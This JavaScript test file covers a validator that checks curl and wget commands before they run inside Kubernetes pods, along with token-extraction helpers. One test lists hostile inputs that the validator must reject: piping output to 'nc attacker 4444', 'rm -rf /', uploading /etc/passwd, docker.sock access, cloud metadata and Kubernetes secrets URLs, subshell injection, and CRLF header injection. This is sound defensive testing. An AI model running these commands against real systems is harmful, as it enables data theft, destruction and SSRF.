import test from 'node:test'
import assert from 'node:assert/strict'
import {
  AGENT_VERSION,
  isBlockedPodHttpHost,
  normalizeWgetOutputToHttp,
  pickBestRunningPod,
  validateAndBuildPodHttpArgv,
} from '../public/tool-build-agent.mjs'
import {
  buildTokenCurlFromTemplate,
  compileCurlToPodHttpSpec,
  extractTokenByPath,
  injectAuthHeaderIntoSpec,
  rewriteSelfServicePodHttpSpec,
} from '../src/tools/build/podHttpValidator.ts'
import {
  extractShortEndpointPath,
  findMatchingTokenEndpointCommand,
  formatShortTokenPresetLabel,
  isTokenEndpointCommand,
  suggestTokenPresetsForCommand,
} from '../src/tools/build/podApiTokenLinks.ts'
import {
  SEED_API_COMMANDS,
  SEED_SHARED_ENV_MAP,
  SEED_TOKEN_PRESETS,
} from './seed-cdt-pod-apis.mjs'

test('Pod HTTP Agent v2.4.0 exports and accepts valid HTTP/HTTPS curl requests', () => {
  assert.equal(AGENT_VERSION, '2.4.0')

  const compiled = compileCurlToPodHttpSpec(
    'curl -k -L -X POST "http://be-ksg:8080/api/orders" -H "Content-Type: application/json" -u "svc:p@ss" -d \'{"orderId":123}\'',
  )
  assert.equal(compiled.ok, true)
  assert.equal(compiled.spec.method, 'POST')
  assert.equal(compiled.spec.insecure, true)
  assert.equal(compiled.spec.followRedirects, true)
  assert.ok(compiled.spec.headers.some((h) => h.key === 'Authorization' && h.value.startsWith('Basic ')))

  const built = validateAndBuildPodHttpArgv(compiled.spec)
  assert.equal(built.curlArgv[0], 'curl')
  assert.ok(built.curlArgv.includes('--noproxy'), 'must bypass HTTP_PROXY for cluster-internal hosts')
  assert.ok(built.curlArgv.includes('--data-raw'), 'must emit --data-raw instead of -d')
  assert.ok(!built.curlArgv.includes('-d'), 'must never emit raw -d flag')
  assert.equal(built.curlArgv.at(-2), '--')
  assert.equal(built.curlArgv.at(-1), 'http://be-ksg:8080/api/orders')
  assert.equal(built.preferTool, 'auto')
  assert.ok(Array.isArray(built.wgetArgv) && built.wgetArgv[0] === 'wget')

  const wgetBuilt = validateAndBuildPodHttpArgv({ ...compiled.spec, preferTool: 'wget' })
  assert.equal(wgetBuilt.preferTool, 'wget')
})

test('compileCurlToPodHttpSpec accepts safe wget commands and blocks file writes', () => {
  const okWget = compileCurlToPodHttpSpec(
    'wget -qO- --header="Authorization: Bearer tok" --post-data=\'{"a":1}\' "http://qldmtc-service:8080/api"',
  )
  assert.equal(okWget.ok, true)
  assert.equal(okWget.spec.method, 'POST')
  assert.equal(okWget.spec.preferTool, 'wget')
  assert.equal(okWget.spec.body, '{"a":1}')
  assert.ok(okWget.spec.headers.some((h) => h.key === 'Authorization' && h.value === 'Bearer tok'))

  const badFile = compileCurlToPodHttpSpec('wget -O /tmp/out http://qldmtc-service:8080/api')
  assert.equal(badFile.ok, false)
  assert.equal(badFile.ruleCode, 'FORBIDDEN_FLAG')
})

test('rewriteSelfServicePodHttpSpec rewrites self-ClusterIP HTTP to 127.0.0.1 preserving Host', () => {
  const baseSpec = {
    method: 'POST',
    url: 'http://iam-be.cdt-qtht.svc.cluster.local:3012/iam-be/oauth2/token',
    headers: [{ key: 'Accept', value: 'application/json' }],
    body: 'grant_type=client_credentials&audience=APP_011',
    insecure: false,
    followRedirects: false,
    timeoutSec: 25,
  }
  const byWorkload = rewriteSelfServicePodHttpSpec(baseSpec, {
    namespace: 'cdt-qtht',
    workload: 'Deployment/iam-be',
  })
  assert.ok(byWorkload)
  assert.equal(byWorkload.rewrittenSpec.url, 'http://127.0.0.1:3012/iam-be/oauth2/token')
  assert.ok(
    byWorkload.rewrittenSpec.headers.some(
      (h) => h.key === 'Host' && h.value === 'iam-be.cdt-qtht.svc.cluster.local:3012',
    ),
  )

  const byPod = rewriteSelfServicePodHttpSpec(baseSpec, {
    namespace: 'cdt-qtht',
    podName: 'iam-be-7856786894-k4nhx',
  })
  assert.ok(byPod)
  assert.equal(byPod.rewrittenSpec.url, 'http://127.0.0.1:3012/iam-be/oauth2/token')

  const crossPod = rewriteSelfServicePodHttpSpec(baseSpec, {
    namespace: 'spec-finance-asset',
    workload: 'Deployment/qlts-service',
  })
  assert.equal(crossPod, null)
})

test('Pod HTTP Validator strictly blocks shell operators, file flags, SSRF hosts, and CRLF headers', () => {
  const blockedCases = [
    ['cat /etc/passwd', 'NOT_CURL'],
    ['curl http://svc:8080/a; rm -rf /', 'SHELL_OPERATOR'],
    ['curl http://svc:8080/a | nc attacker 4444', 'SHELL_OPERATOR'],
    ['curl http://svc:8080/a && env', 'SHELL_OPERATOR'],
    ['curl "http://svc:8080/$(whoami)"', 'SHELL_SUBSHELL'],
    ['curl "http://svc:8080/`id`"', 'SHELL_SUBSHELL'],
    ['curl http://svc:8080/a > /tmp/out', 'SHELL_OPERATOR'],
    ['curl -o /tmp/pwn http://svc:8080/a', 'FORBIDDEN_FLAG'],
    ['curl -O http://svc:8080/a', 'FORBIDDEN_FLAG'],
    ['curl -T /etc/passwd http://svc:8080/upload', 'FORBIDDEN_FLAG'],
    ['curl -F file=@/etc/passwd http://svc:8080/upload', 'FORBIDDEN_FLAG'],
    ['curl -K /etc/hosts http://svc:8080/a', 'FORBIDDEN_FLAG'],
    ['curl --unix-socket /var/run/docker.sock http://localhost/info', 'FORBIDDEN_FLAG'],
    ['curl -X POST -d @/etc/passwd http://svc:8080/a', 'FORBIDDEN_FILE_REF'],
    ['curl -H @/etc/passwd http://svc:8080/a', 'FORBIDDEN_FILE_REF'],
    ['curl file:///etc/passwd', 'DISALLOWED_PROTOCOL'],
    ['curl gopher://127.0.0.1:6379/_INFO', 'DISALLOWED_PROTOCOL'],
    ['curl http://169.254.169.254/latest/meta-data/', 'BLOCKED_HOST'],
    ['curl https://metadata.google.internal/computeMetadata/v1/', 'BLOCKED_HOST'],
    ['curl https://kubernetes.default.svc/api/v1/secrets', 'BLOCKED_HOST'],
    ['curl http://svc:8080/{{MISSING_VAR}}', 'UNRESOLVED_VAR'],
  ]

  for (const [cmd, expectedCode] of blockedCases) {
    const res = compileCurlToPodHttpSpec(cmd)
    assert.equal(res.ok, false, `Expected blocked for: ${cmd}`)
    assert.equal(res.ruleCode, expectedCode, `Unexpected code for: ${cmd}`)
  }

  // Agent layer independently blocks SSRF & CRLF even if client is bypassed
  assert.equal(isBlockedPodHttpHost('169.254.169.254'), true)
  assert.equal(isBlockedPodHttpHost('kubernetes.default.svc'), true)
  assert.equal(isBlockedPodHttpHost('be-ksg.sit.svc.cluster.local'), false)
  assert.throws(() =>
    validateAndBuildPodHttpArgv({
      method: 'GET',
      url: 'http://be-ksg:8080/test',
      headers: [{ key: 'X-Bad', value: 'ok\r\nX-Injected: evil' }],
    }),
  )
  assert.throws(() =>
    validateAndBuildPodHttpArgv({
      method: 'GET',
      url: 'https://kubernetes.default.svc/api/v1/namespaces',
      headers: [],
    }),
  )
})

test('pickBestRunningPod prefers Ready Running pod over CrashLoop/Pending', () => {
  const pods = [
    { name: 'be-ksg-aaa', ownerWorkload: 'Deployment/be-ksg', phase: 'Failed', statusReason: 'CrashLoopBackOff', readyCount: 0, totalContainers: 1, restarts: 9 },
    { name: 'be-ksg-bbb', ownerWorkload: 'Deployment/be-ksg', phase: 'Running', statusReason: 'Running', readyCount: 0, totalContainers: 1, restarts: 2 },
    { name: 'be-ksg-ccc', ownerWorkload: 'Deployment/be-ksg', phase: 'Running', statusReason: 'Running', readyCount: 1, totalContainers: 1, restarts: 0 },
  ]
  const picked = pickBestRunningPod(pods, { workload: 'Deployment/be-ksg' })
  assert.equal(picked.name, 'be-ksg-ccc')

  assert.throws(() => pickBestRunningPod(pods, { workload: 'Deployment/missing' }))
  assert.throws(() =>
    pickBestRunningPod([pods[0]], { workload: 'Deployment/be-ksg' }),
  )
})

test('normalizeWgetOutputToHttp merges stderr HTTP headers with stdout JSON body and BusyBox errors', () => {
  const raw = normalizeWgetOutputToHttp(
    '{"ok":true}',
    '  HTTP/1.1 200 OK\n  Content-Type: application/json\n  Content-Length: 11\n',
  )
  assert.match(raw, /^HTTP\/1\.1 200 OK\nContent-Type: application\/json\nContent-Length: 11\n\n\{"ok":true\}$/)

  const err401 = normalizeWgetOutputToHttp(
    '',
    'wget: server returned error: HTTP/1.1 401 Unauthorized\n',
  )
  assert.match(err401, /^HTTP\/1\.1 401 Unauthorized\n\n$/)

  const emptyPost = validateAndBuildPodHttpArgv({
    method: 'POST',
    url: 'http://qldmtc-service:8080/qldmtc-be/api/v1/fis-catalog/sync',
    headers: [],
    body: '',
  })
  assert.ok(emptyPost.wgetArgv.includes('--post-data='), 'empty-body POST must still emit --post-data= for BusyBox wget')
})

test('extractTokenByPath handles explicit paths, array indexing, auto-detection, and errors', () => {
  const nested = JSON.stringify({ code: 0, data: { accessToken: 'eyJhbGciOiJIUzI1NiJ9.payload.sig' } })
  assert.deepEqual(extractTokenByPath(nested, 'data.accessToken'), {
    token: 'eyJhbGciOiJIUzI1NiJ9.payload.sig',
    matchedPath: 'data.accessToken',
  })
  assert.deepEqual(extractTokenByPath(nested), {
    token: 'eyJhbGciOiJIUzI1NiJ9.payload.sig',
    matchedPath: 'data.accessToken',
  })

  const arrJson = JSON.stringify({ items: [{ jwt: 'tok_from_array_123456' }] })
  assert.equal(extractTokenByPath(arrJson, 'items[0].jwt').token, 'tok_from_array_123456')

  assert.equal(extractTokenByPath('plain_raw_token_abcdef1234').token, 'plain_raw_token_abcdef1234')
  assert.equal(extractTokenByPath('<html>401 Unauthorized</html>').token, null)
  assert.equal(extractTokenByPath(nested, 'data.missingField').token, null)
})

test('buildTokenCurlFromTemplate and injectAuthHeaderIntoSpec wire App gửi/nhận + Secret cleanly', () => {
  const curl = buildTokenCurlFromTemplate({
    method: 'POST',
    url: 'http://auth-service:8080/token',
    placement: 'json',
    senderApp: 'khsk',
    receiverApp: 'ksg',
    secret: 'top_secret_#1',
  })
  assert.ok(curl.includes('--data-raw'))
  assert.ok(curl.includes('"senderApp":"khsk"'))
  assert.ok(curl.includes('"receiverApp":"ksg"'))
  assert.ok(curl.includes('"secret":"top_secret_#1"'))

  const compiled = compileCurlToPodHttpSpec(curl)
  assert.equal(compiled.ok, true)

  const injected = injectAuthHeaderIntoSpec(
    { method: 'GET', url: 'http://be-ksg:8080/me', headers: [{ key: 'Authorization', value: 'Bearer old' }], body: '', insecure: false, followRedirects: false, timeoutSec: 25 },
    'Authorization',
    'new_tok_999',
    'Bearer ',
  )
  assert.equal(injected.headers.length, 1)
  assert.equal(injected.headers[0].value, 'Bearer new_tok_999')
})

test('extractTokenByPath handles BOM and escaped/nested JSON strings safely', () => {
  const withBom = '\uFEFF{"status":"OK","result":{"access_token":"tok_bom_12345678"}}'
  assert.deepEqual(extractTokenByPath(withBom), {
    token: 'tok_bom_12345678',
    matchedPath: 'result.access_token',
  })
})

test('buildTokenCurlFromTemplate supports Viettel IAM iam-basic client_credentials + audience', () => {
  const curl = buildTokenCurlFromTemplate({
    method: 'POST',
    url: '{{IAM_K8S_URL_SIT}}/oauth2/token',
    placement: 'iam-basic',
    senderApp: 'gsgdck',
    receiverApp: 'APP_011',
    secret: 's3cr3t!',
    vars: SEED_SHARED_ENV_MAP,
  })
  const expectedBasic = Buffer.from('gsgdck:s3cr3t!', 'utf8').toString('base64')
  assert.ok(curl.includes('http://iam-be.cdt-qtht.svc.cluster.local:3012/iam-be/oauth2/token'))
  assert.ok(curl.includes(`Authorization: Basic ${expectedBasic}`))
  assert.ok(curl.includes('Content-Type: application/x-www-form-urlencoded'))
  assert.ok(curl.includes('Accept: application/json'))
  assert.ok(curl.includes('grant_type=client_credentials&audience=APP_011'))

  const compiled = compileCurlToPodHttpSpec(curl)
  assert.equal(compiled.ok, true)
})

test('all seeded SIT & UAT CDT integration API commands pass strict Pod HTTP validator', () => {
  const sitCmds = SEED_API_COMMANDS.filter((c) => c.envId === 'sit')
  const uatCmds = SEED_API_COMMANDS.filter((c) => c.envId === 'uat')
  assert.ok(sitCmds.length >= 120, `expected >= 120 SIT commands, got ${sitCmds.length}`)
  assert.equal(sitCmds.length, uatCmds.length, 'SIT and UAT command counts must match')
  assert.ok(SEED_TOKEN_PRESETS.some((p) => p.id.startsWith('preset_sit_')))
  assert.ok(SEED_TOKEN_PRESETS.some((p) => p.id.startsWith('preset_uat_')))

  // Verify real K8s SIT vs UAT context path differences
  assert.equal(
    SEED_SHARED_ENV_MAP.QLDTXDCB_K8S_URL_SIT,
    'http://qldtxdcb-service.spec-finance-asset.svc.cluster.local:8080/qldtxdcb',
  )
  assert.equal(
    SEED_SHARED_ENV_MAP.QLDTXDCB_K8S_URL_UAT,
    'http://qldtxdcb-service.spec-finance-asset.svc.cluster.local:8080/qldtxdcb-be',
  )
  assert.equal(
    SEED_SHARED_ENV_MAP.QLDTHD_K8S_URL_SIT,
    'http://qldthd-service.spec-finance-asset.svc.cluster.local:8080/qldthd-be',
  )
  assert.equal(
    SEED_SHARED_ENV_MAP.QLDTHD_K8S_URL_UAT,
    'http://qldthd-service.spec-finance-asset.svc.cluster.local:8080/qldthd',
  )

  const presetIds = new Set(SEED_TOKEN_PRESETS.map((p) => p.id))
  const seenIds = new Set()

  for (const cmd of SEED_API_COMMANDS) {
    assert.ok(!seenIds.has(cmd.id), `Duplicate seed command id: ${cmd.id}`)
    seenIds.add(cmd.id)
    assert.ok(cmd.id.startsWith(`cdt_${cmd.envId}_`))
    assert.equal(cmd.podTarget?.envId, cmd.envId)
    if (cmd.tokenPresetId) {
      assert.ok(presetIds.has(cmd.tokenPresetId), `Unknown presetId ${cmd.tokenPresetId} on ${cmd.id}`)
      assert.ok(cmd.tokenPresetId.startsWith(`preset_${cmd.envId}_`), `Cross-env preset on ${cmd.id}`)
    }
    const resolved = cmd.command.replace(/\{\{([A-Za-z0-9_.-]+)\}\}/g, (full, key) =>
      Object.prototype.hasOwnProperty.call(SEED_SHARED_ENV_MAP, key) ? SEED_SHARED_ENV_MAP[key] : full,
    )
    const compiled = compileCurlToPodHttpSpec(resolved)
    assert.equal(compiled.ok, true, `Seeded command ${cmd.id} failed validator: ${compiled.ok ? '' : compiled.errorVi}`)
    if (compiled.ok && cmd.podTarget?.workload?.startsWith('Deployment/')) {
      const targetSvc = cmd.podTarget.workload.slice('Deployment/'.length).toLowerCase()
      const hostMatch = compiled.spec.url.match(/^https?:\/\/([^/:]+)\.([^/:]+\.svc\.cluster\.local)(?:[:/]|$)/i)
      if (hostMatch) {
        assert.notEqual(
          hostMatch[1].toLowerCase(),
          targetSvc,
          `Seeded command ${cmd.id} targets ${cmd.podTarget.workload} calling its own ClusterIP (${hostMatch[1]}), risking K8s hairpin timeout`,
        )
      }
    }
  }
})

test('podApiTokenLinks identifies token endpoints, formats labels, extracts paths, and suggests presets', () => {
  assert.equal(
    isTokenEndpointCommand({ id: 'cdt_sit_iam_token', command: 'curl -X POST "{{IAM_K8S_URL_SIT}}/oauth2/token"' }),
    true,
  )
  assert.equal(
    isTokenEndpointCommand({ id: 'cdt_sit_fis_goods', command: 'curl -X GET "{{FIS_PARTNER_URL_SIT}}/goods"' }),
    false,
  )

  assert.equal(
    formatShortTokenPresetLabel({
      name: '[SIT] QLDMTC → FIS Quản lý hàng',
      senderApp: 'gsgdck',
      receiverApp: 'APP_011',
    }),
    'QLDMTC → FIS',
  )
  assert.equal(
    formatShortTokenPresetLabel({
      name: '[UAT] QLĐT-HĐ → IAM Directory',
      senderApp: 'QLDTHD',
      receiverApp: 'IAM',
    }),
    'QLĐT-HĐ → IAM',
  )

  assert.equal(
    extractShortEndpointPath('curl -X GET "{{IAM_K8S_URL_SIT}}/api/v1/authz/permissions?module=GSGDCK"'),
    '/api/v1/authz/permissions?module=GSGDCK',
  )
  assert.equal(
    extractShortEndpointPath('curl -X GET "http://127.0.0.1:8080/qldmtc-be/actuator/health"'),
    '/qldmtc-be/actuator/health',
  )

  const sitPreset = SEED_TOKEN_PRESETS.find((p) => p.id === 'preset_sit_dmtc_fis')
  const uatPreset = SEED_TOKEN_PRESETS.find((p) => p.id === 'preset_uat_dmtc_fis')
  const mockCmds = SEED_API_COMMANDS.slice(0, 2).concat(
    SEED_API_COMMANDS.filter((c) => c.id === 'cdt_sit_iam_token' || c.id === 'cdt_uat_iam_token'),
  ).map((c) => ({ ...c, meta: { tokenPresetId: c.tokenPresetId, podTarget: c.podTarget } }))

  assert.equal(findMatchingTokenEndpointCommand({ preset: sitPreset, commands: mockCmds })?.id, 'cdt_sit_iam_token')
  assert.equal(findMatchingTokenEndpointCommand({ preset: uatPreset, commands: mockCmds })?.id, 'cdt_uat_iam_token')

  const fisSuggestions = suggestTokenPresetsForCommand({
    command: 'curl -X GET "{{FIS_PARTNER_URL_SIT}}/goods"',
    groupTag: 'FIS',
    envId: 'sit',
    presets: SEED_TOKEN_PRESETS,
  })
  assert.equal(fisSuggestions[0]?.id, 'preset_sit_dmtc_fis')

  const healthSuggestions = suggestTokenPresetsForCommand({
    command: 'curl -X GET "{{QLTS_K8S_URL_SIT}}/actuator/health"',
    groupTag: 'QLTS',
    envId: 'sit',
    presets: SEED_TOKEN_PRESETS,
  })
  assert.equal(healthSuggestions.length, 0)
})
